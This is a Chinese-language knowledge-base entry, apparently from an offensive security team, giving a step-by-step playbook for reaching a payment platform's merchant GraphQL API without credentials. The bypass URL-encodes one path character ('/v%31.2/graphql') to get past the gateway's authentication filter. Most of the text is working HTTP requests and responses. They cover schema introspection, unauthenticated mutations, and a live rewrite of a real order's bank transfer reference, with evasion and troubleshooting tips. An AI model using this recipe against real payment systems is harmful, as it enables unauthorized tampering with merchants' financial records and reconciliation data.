# /v1.2 商户网关前缀过滤器 URL 编码绕过 → 零凭据 GraphQL（含真实订单 UTR 写入）

> 通用机理、编码变体清单、以及「哪些前缀过滤器不吃这一套」的边界，见 **kb#29347**
> （Spring 应用前缀认证过滤器 URL 编码首段绕过 / `/openapi` 实例）。
> 本条只记录它在 **`/v1.2` 商户网关 + GraphQL 写面** 上的实例、判据与实测证据。

## 适用面与前置

- 目标为 Java Spring / Tomcat 单体（本族：`platform-web` 单体，H5 `/app` + 后台 `/admin` + 商户 API `/v1.2` + GraphQL `/v1.2/graphql`）。
- 零账号、零 Cookie、零商户号、零 secretKey、零签名、零 IP 白名单。
- 必须能**直连源站**（已知源站 IP 时用 `Host:` 指定 vhost；域名入口经 CDN 亦可，但路径规范化行为要实测）。
  `curl --noproxy '*'`；Python 用 `http.client` 或 `requests(trust_env=False)`。**走平台记录代理会 502/000/TLS EOF 或改写响应 = 全假阴性。**
- 需要**一个真实订单 uuid**：可从免鉴权的 `/cashier/{uuid}` 或商户接入文档页 `/merchant-api.html` 的示例中获得。
- 写面纪律：只做「写 → 独立信道读回 → 还原」，**不建单、不发起代付、不改状态机**。

## 步骤 0 · 三态基线（缺一不可）

「编码绕过」与「应用整层放开」必须用第三条基线区分开。

```http
POST /v1.2/graphql HTTP/1.1
Host: <vendor-host>
Content-Type: application/json

{"query":"{__typename}"}
→ 200 / 37B  {"code":401,"message":"Unauthorized"}          # 基线 A：原路径被前缀过滤器拦
```

```http
POST /v1.2/graphql HTTP/1.1
Host: <vendor-host>
Content-Type: application/json
x-guarder-id: <merchant-code>
<按文档 §2.1 计算的 HMAC-SHA512 签名头>

{"query":"{__typename}"}
→ 200 / 44B  code:4001 "Merchant not found"                  # 基线 B：过滤器内确有商户解析逻辑
```

```http
POST /v%31.2/graphql HTTP/1.1
Host: <vendor-host>
Content-Type: application/json

{"query":"{__typename}"}
→ 200 / 31B  {"data":{"__typename":"Query"}}                 # 命中：过滤器未执行，直达 GraphQL
```

补充对照（证明原路径确实不通，排除「只是少了某个头」）：

- 原路径 `/v1.2/graphql` 用真实商户号 → `code:4003`「IP不在白名单」；
- 伪造 12 种客户端 IP 头 × 8 个值共 136 次 → 全部 4003；
- ⇒ 原路径不可达，**编码路径才是入口**。

判据：A ≠ C，且 B 存在（过滤器内确有鉴权/商户逻辑），才能称「绕过」。

## 步骤 1 · introspection 全开

```http
POST /v%31.2/graphql HTTP/1.1
Host: <vendor-host>
Content-Type: application/json

{"query":"{__schema{types{name kind fields{name args{name type{name kind ofType{name}}}}}}}"}
→ 200，完整 schema
```

本族实测暴露面：

- Query：`orderRetrieve` / `transactionRetrieve` / `userWalletRetrieve` / `payoutOrderRetrieve`
- Mutation：`merchantOrderCreate` / `merchantOrderUpdate` / `payoutOrderCreate` / `orderUpdateTransactionId` / `supplement`
- 输入类型字段全量可枚举，例如
  `MerchantOrderCreateInput{amount,currency,merchantOrderNo,callbackUrl,description,payerIp,passcode}`、
  `PayoutOrderCreateInput{amount,payeeAccount,payeeName,payeeIfsc,callbackUrl}`、
  `OrderFilter{uuid,code,externalId,status,amount,createdStart,createdEnd}`。
- 价值：即使当前实例写面被堵，`callbackUrl/payerIp/passcode` 等字段名也足以直接拼出合法 `merchantOrderCreate` body，等另一个实例 resolver 漏鉴权即开单。

## 步骤 2 · resolver 认证覆盖矩阵（差异即判据）

逐个操作发最小合法 payload，看是否出现商户上下文错误：

| 操作 | 结果 |
|---|---|
| `orderRetrieve` / `transactionRetrieve` / `userWalletRetrieve` / `payoutOrderRetrieve` / `merchantOrderCreate` / `payoutOrderCreate` / `supplement` | `{"errors":[{"message":"Merchant not authenticated","extensions":{"code":"401","classification":"BUSINESS"}}]}` |
| `merchantOrderUpdate(inputs:[{uuid, externalIPForPayer}])` | **200 + `data`** |
| `orderUpdateTransactionId(entities:[{uuid, transactionId}])` | **200 + `data`** |

⇒ 后两个 resolver 完全没有商户上下文校验，属「同族接口中漏做鉴权」，不是设计行为。

## 步骤 3 · 只读基线信道（写前写后比对用）

收银台自身免鉴权，可作为**独立于 GraphQL 的**验真信道：

```http
GET /cashier/<ORDER_UUID> HTTP/1.1
Host: <vendor-host>
→ 200  {"code":200,"data":{"orderNo":"<ORDER_NO>","amount":<AMOUNT>,"merchantName":"<MERCHANT>","utr":"<ORIGINAL_UTR>","status":"S"}}
```

## 步骤 4 · 决定性写入证据（写 → 读 → 还原）

```http
POST /v%31.2/graphql HTTP/1.1
Host: <vendor-host>
Content-Type: application/json

{"query":"mutation{orderUpdateTransactionId(entities:[{uuid:\"<ORDER_UUID>\",transactionId:\"ZZ<TS>PROBE\"}]){uuid transactionId}}"}
→ 200  {"data":{"orderUpdateTransactionId":[{"uuid":"<ORDER_UUID>","transactionId":"ZZ<TS>PROBE"}]}}
```

```http
GET /cashier/<ORDER_UUID> HTTP/1.1
Host: <vendor-host>
→ 200  data.utr = "ZZ<TS>PROBE"   （status 仍为 "S"）        # 独立信道读回已变 ⇒ 真实落库
```

```http
POST /v%31.2/graphql HTTP/1.1
Host: <vendor-host>
Content-Type: application/json

{"query":"mutation{orderUpdateTransactionId(entities:[{uuid:\"<ORDER_UUID>\",transactionId:\"<ORIGINAL_UTR>\"}]){uuid transactionId}}"}
→ 200  写入原值；随后 /cashier 读回 utr 复原             # 可逆，本次未造成资金/状态变化
```

**负控（必做）**：随机 uuid 与 `"1' OR 1=1--"` 均须返回 `{"data":{"orderUpdateTransactionId":[]}}`。
只有「真实 uuid 返对象、伪 uuid 返空数组」才证明该 mutation 按主键命中真实业务记录，而不是回显入参。

注意事项：
- 投影里多选 `status` 这类非空字段可能触发 `NullValueInNonNullableField`——此时**写入已成功**，不要误判为失败；用独立信道（步骤 3）复核。
- 该字段是对账凭据（银行/UPI 转账凭证号），写入即篡改资金归属依据，务必立即还原。

## 步骤 5 · 同族实例复核（判「代码族缺陷」而非单机配置）

换一台同族实例（另一源站 IP + 另一 vhost），只发无副作用的请求：

```http
POST /v%31.2/graphql  {"query":"{__typename}"}       → 200 / 31B
POST /v%31.2/graphql  merchantOrderUpdate(不存在 uuid)
POST /v%31.2/graphql  orderUpdateTransactionId(不存在 uuid) → 200（返回空数组）
```

若同样绕过 ⇒ 代码族缺陷，不是某台机器的 nginx/配置问题。

## 判据速查

| 观测 | 结论 |
|---|---|
| `/v1.2/graphql` → 37B `{"code":401,...}` | 过滤器生效（基线 A） |
| `/v1.2/graphql` + 任意伪凭据 → `code:4001` | 过滤器内确有商户解析（基线 B） |
| `/v%31.2/graphql` → 31B `{"data":{"__typename":"Query"}}` | **绕过成立** |
| `/v%31.2/graphql` 返回 401 37B | 该应用按解码后路径匹配，本结论不适用（换编码变体见 kb#29347） |
| introspection 返 `{"errors":[...]}` | GraphQL 层另有守卫，需换 mutation/字段继续探 |
| 写后 `/cashier` 未变 | 未落库：可能命中了缓存/只读副本，或 uuid 不存在 |

## 失败时的常见原因（按命中率排序）

1. **走了代理/mitm**：502/000/TLS EOF 或响应被改写 → 全阴性。必须 `--noproxy '*'`。
2. **编码了分隔符**：`%2F`、`../` 会被 nginx/Tomcat 在 Filter 之前拒绝（400）。只编码**路径段内部**的普通字符。
3. **curl 自动归一化**：需要 `--path-as-is`（本族 `%31` 一般不需要，但换 `%2e`/`%2f` 类变体时必须）。
4. **只测原路径就下结论**：原路径恒 `code:4003`「IP不在白名单」会让人误以为整层不可用。
5. **只信 `{__typename}`**：必须再取 introspection + 一个 resolver 级响应，排除「网关伪造的 200 假象」。
6. **写面只看 mutation 回显**：必须用独立只读信道（`/cashier/{uuid}`）读回比对，否则无法排除「只回显入参」。

## 影响说明

- 零前置：一个 URL 编码即穿过 `/v1.2` 整条商户网关（商户号/签名/白名单全免）。
- 写面真实：`orderUpdateTransactionId` 可改写任意真实订单的 transactionId（UTR）。配合可公开获得的 orderUuid，等价于「把订单标记为已用某凭证付款」，构成对账与资金归属的篡改能力。
- 未升级为 critical 的依据：仅做同值回写与还原，未改变资金归属、未发起代付/提现、未取得主机权限；「伪造 UTR → 实际出账」这一资金结果未取证。